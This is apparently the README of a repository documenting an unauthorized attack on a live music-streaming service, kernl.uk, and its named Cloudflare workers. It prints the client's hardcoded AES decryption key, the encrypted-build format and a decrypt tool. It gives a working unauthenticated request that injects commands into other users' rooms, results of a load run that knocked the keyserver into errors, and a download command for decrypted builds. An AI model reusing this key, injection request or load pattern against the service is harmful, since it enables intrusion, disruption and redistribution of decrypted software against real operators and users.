# kernl.uk

stolen from liner.wtf, aka tryliner.fun, https://github.com/tryliner/desktop
linux package.json still has author hkamori (me), app-update.yml has owner CHANGE-ME

## target

```
kernl.uk                              site, cloudflare pages proxy
kernl-api.00msingh0911.workers.dev    api, cloudflare worker
mymusic-keys.00msingh0911.workers.dev keyserver, second worker
kernl.uk/api/*                        site api, cookies, separate backend
discord.gg/2fYDv65uzr                 key distribution
discord.gg/EtE8CzZZtV                 second invite, in binary
```

clients

```
kernl-android.apk         17 049 542 B   capacitor webview, com.gavin.mymusic
kernl-windows-setup.exe    5 518 639 B   nsis, tauri, kernl.exe 18.5 MB
kernl-linux.AppImage     183 923 253 B   electron, app.asar 257 MB
kernl.ipa                 10 857 754 B   ios, v1 container
```

## gate

```
client starts
  -> GET /v1/check on keyserver, headers: key + jwt + X-Kernl-Release
     -> 200 key alive
     -> 403 update_required, client disables itself
     -> 401/403 KEY_INVALID, no key
  -> /v1/sync pulls commands
  -> /v1/usage reports once a day
```

## encryption key

binaries are served encrypted, aes-256-gcm, magic `KERNLIPA`
key is hardcoded in client as two byte arrays, xored together

```
A = 66 d1 40 9c 27 bf 11 56 5c ca 6c a1 3e f3 ca 50
    f2 2e 79 20 13 de a4 10 ea e7 09 ac 73 aa 4b 90
B = 21 1c ee 45 d3 32 2b 6e 35 7b 71 cf 6b 8b 75
    eb 7a b1 43 f5 96 d0 cf d5 e3 3d 0d e9 49 32 67 e0

KEY = A xor B
    = 47cdaed9f48d3a3869b11d6e5578bfbb889f3ad5850e6bc509da04453a982c70
```

rotating key breaks all existing installs

format

```
[0..7]   KERNLIPA
[8]      version 2, chunked gcm
[9..20]  12 byte base nonce
[17..20] chunkLen, le32, last 4 bytes of nonce

chunks: chunkLen plaintext + 16 tag
  nonce = base[0..7] ++ be32(index)
  aad   = [last chunk ? 1 : 0]
```

decrypt script in `tools/decrypt.js`

## api

### main worker

```
GET  /                                     {"ok":true,"service":"kernl-api"}
POST /v1/auth/register                     email, password, username, accessKey
POST /v1/auth/login                        email, password, returns accessToken + refreshToken
POST /v1/auth/logout                       204
POST /v1/auth/refresh                      refreshToken
GET  /v1/me                                profile
GET  /v1/users/{id}                        profile + email leak
GET  /v1/users/search?q=                   returns []
GET  /v1/update/{platform}/file            X-Access-Key, encrypted build
POST /v1/presence/heartbeat                204, accepts foreign userId
GET  /v1/sync?group=                       room:CODE and acct:USERID
GET  /v1/sync/last
POST /v1/sync/command                      command into room
POST /v1/sync/leave
GET  /v1/explore/popular
```

platform: android, windows, linux, ios

### keyserver

```
GET  /v1/check          role, label, account, messages
POST /v1/check
GET  /v1/keys           403, admin only
POST /v1/keys           403, admin only
POST /v1/usage          accepts any listenMs and plays
POST /v1/account/link   links key to account
POST /v1/messages/read  marks messages read
```

required headers

```
Authorization: Bearer <access key>
X-Liner-Token: <account jwt>
X-Device-Id: <random>
X-Kernl-Release: V1.0811
```

role comes from key record on server

### site api

```
GET /api/health    {"ok":true,"database":true,"keyServer":true,"bot":{"reachable":true,"discordToken":true,"ownerConfigured":true}}
/api/*             401 UNAUTHORIZED
POST /api/*        403 FORBIDDEN
```

cookies: `__Host-ka_at`, `__Host-ka_rt`, `__Host-ka_rm`, `__Host-ka_dev`

## findings

| what | severity |
|---|---|
| static aes key in client | critical |
| `/v1/update/*` no rate limit | high |
| key reuses on any device, unlimited times | high |
| `/v1/users/{id}` returns email | medium |
| `/v1/sync` for `room:` no auth | medium |
| `/v1/sync/command` accepts any target with any valid jwt | medium |
| `presence/heartbeat` accepts foreign userId | low |
| `/v1/usage` no validation | low |
| `/v1/check` global version kill switch | note |
| keyserver 5xx under load | low |

## surface that did not fall (framework defaults, not their work)

```
sql injection          parameterized        next to an api key path with no rate limit
path traversal         platform whitelist   next to a keyserver that 5xx's under load
jwt forgery            401                  next to a key that is not device-bound
hs256 secret           not in 10k wordlist  next to a static aes key in the apk
mass assignment        ignored              next to rooms with no auth at all
prototype pollution    no effect            next to debug env hooks in the release
x-user-id headers      401                  next to presence you can spoof anyway
login limiter          10/429, xff ignored  next to an install path with no real auth
site /api              401 except health    cloudflare is the whole perimeter
ssrf via import        fetches nothing      commands that accept any target
storage bomb           sanitized            sync for rooms with no auth
```

`acct:` groups return 401 without auth, 403 with another jwt. the things that
held are the things rust and a jwt crate gave them. the things they wrote are
the things that are open.

## rooms

```js
function Em(){ return [...crypto.getRandomValues(new Uint8Array(6))]
  .map(b => 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789'[b % 32]).join(''); }
```

32^6 = 1.07 billion combinations
`POST /v1/sync/command` has no auth check on room

```
POST /v1/sync/command {"group":"room:ZZ9Y8X","target":"all","command":{"type":"play","trackId":"yt:injected"}}
-> 200 {"ok":true}
```

## load

```
4000 requests, 64 concurrency, on /v1/account/link
  200  804
  409   56
  500 3140

/v1/check every 500ms during load
  200   19
  500    6

after load
  200  5 of 5
```

## builds

```
builds/enc-android.bin         16.3 MB   encrypted
builds/enc-ios.bin             10.4 MB   v1 container
builds/enc-windows.bin          5.3 MB   encrypted
builds/kernl-android.apk       16.3 MB   decrypted
builds/kernl-windows-setup.exe  5.3 MB   decrypted
```

linux builds 175.4 MB in release `v1.0811`

```
gh release download v1.0811 --repo feralbureau/kernl
```

## repo

```
README.md            this
docs/recon.md        asset map
docs/crypto.md       encryption format and keys
docs/api.md          backends api
docs/findings.md     findings with proof
docs/verdict.md      bottom line
tools/               scripts
builds/              small binaries
```
